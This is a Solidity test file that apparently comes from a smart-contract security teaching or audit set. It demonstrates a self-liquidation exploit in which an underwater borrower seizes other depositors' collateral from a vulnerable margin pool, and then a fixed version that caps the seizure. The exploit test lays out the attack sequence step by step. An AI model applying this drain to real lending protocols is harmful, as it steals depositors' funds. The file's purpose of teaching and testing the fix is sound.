// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {MockToken} from "../src/MockToken.sol";
import {VulnerableMarginPool, FixedMarginPool} from "../src/Case09_LiquidationBadDebtDrain.sol";

contract Case09_LiquidationBadDebtDrainTest is MiniTest {
    MockToken internal collToken;
    MockToken internal debtToken;

    address internal lp = address(0x101);
    address internal innocentDepositor = address(0x102);
    address internal attacker = address(0xBAD);

    function setUp() public {
        collToken = new MockToken("Wrapped ETH", "WETH");
        debtToken = new MockToken("USD Coin", "USDC");
    }

    function test_Exploit_UnderwaterSelfLiquidationDrainsSharedCollateral() public {
        VulnerableMarginPool pool = new VulnerableMarginPool(collToken, debtToken);

        // LP funds debt liquidity; innocent user deposits 500e6 collateral into pool
        debtToken.mint(lp, 500e6);
        vm.startPrank(lp);
        debtToken.approve(address(pool), 500e6);
        pool.provideLiquidity(500e6);
        vm.stopPrank();

        collToken.mint(innocentDepositor, 500e6);
        vm.startPrank(innocentDepositor);
        collToken.approve(address(pool), 500e6);
        pool.depositAndBorrow(500e6, 0);
        vm.stopPrank();

        // Attacker deposits 100e6 collateral and borrows 90e6 debt
        collToken.mint(attacker, 100e6);
        vm.startPrank(attacker);
        collToken.approve(address(pool), 100e6);
        pool.depositAndBorrow(100e6, 90e6);
        vm.stopPrank();

        // Collateral drops 40% (1.0 -> 0.6): attacker collateral worth 60e6 < 90e6 debt
        pool.setCollateralPrice(0.6e18);

        // Attacker self-liquidates 90e6 debt and seizes 165e6 collateral (worth 99e6 = 90e6 + 10% bonus)
        // Stealing 65e6 collateral directly from innocentDepositor's balance in the pool!
        vm.startPrank(attacker);
        debtToken.approve(address(pool), 90e6);
        pool.liquidate(attacker, 90e6);
        vm.stopPrank();

        assertEq(collToken.balanceOf(attacker), 165e6, "Attacker extracted more collateral than deposited");
        assertTrue(
            collToken.balanceOf(address(pool)) < pool.userCollateral(innocentDepositor),
            "Pool left insolvent for innocent depositors"
        );
    }

    function test_Fix_CappedSeizeAndBadDebtRealizationProtectsInnocentCollateral() public {
        FixedMarginPool pool = new FixedMarginPool(collToken, debtToken);

        debtToken.mint(lp, 500e6);
        vm.startPrank(lp);
        debtToken.approve(address(pool), 500e6);
        pool.provideLiquidity(500e6);
        vm.stopPrank();

        collToken.mint(innocentDepositor, 500e6);
        vm.startPrank(innocentDepositor);
        collToken.approve(address(pool), 500e6);
        pool.depositAndBorrow(500e6, 0);
        vm.stopPrank();

        collToken.mint(attacker, 100e6);
        vm.startPrank(attacker);
        collToken.approve(address(pool), 100e6);
        pool.depositAndBorrow(100e6, 90e6);
        vm.stopPrank();

        pool.setCollateralPrice(0.6e18);

        vm.startPrank(attacker);
        debtToken.approve(address(pool), 90e6);
        pool.liquidate(attacker, 90e6);
        vm.stopPrank();

        // Liquidator cannot seize beyond userCollateral (100e6); innocent user's 500e6 remains intact
        assertEq(collToken.balanceOf(attacker), 100e6, "Seize strictly capped at user collateral");
        assertEq(
            collToken.balanceOf(address(pool)),
            pool.userCollateral(innocentDepositor),
            "Innocent collateral stays 100% solvent"
        );
        assertGt(pool.totalBadDebt(), 0, "Residual underwater debt explicitly accounted");
    }
}
